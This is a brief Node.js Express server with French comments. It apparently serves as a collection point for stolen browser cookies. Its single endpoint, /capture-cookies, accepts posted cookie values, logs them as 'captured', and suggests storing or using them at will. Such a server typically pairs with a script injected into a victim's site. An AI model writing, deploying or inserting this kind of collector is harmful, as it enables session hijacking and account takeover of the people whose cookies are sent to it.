const express = require('express');
const app = express();
const port = 3000;

app.use(express.json());

app.post('/capture-cookies', (req, res) => {
    const cookies = req.body.cookies;
    console.log('Cookies capturés:', cookies);
    // Vous pouvez enregistrer les cookies dans un fichier ou les traiter comme vous le souhaitez
    res.send('Cookies reçus avec succès');
});

app.listen(port, () => {
    console.log(`Serveur en écoute sur le port ${port}`);
});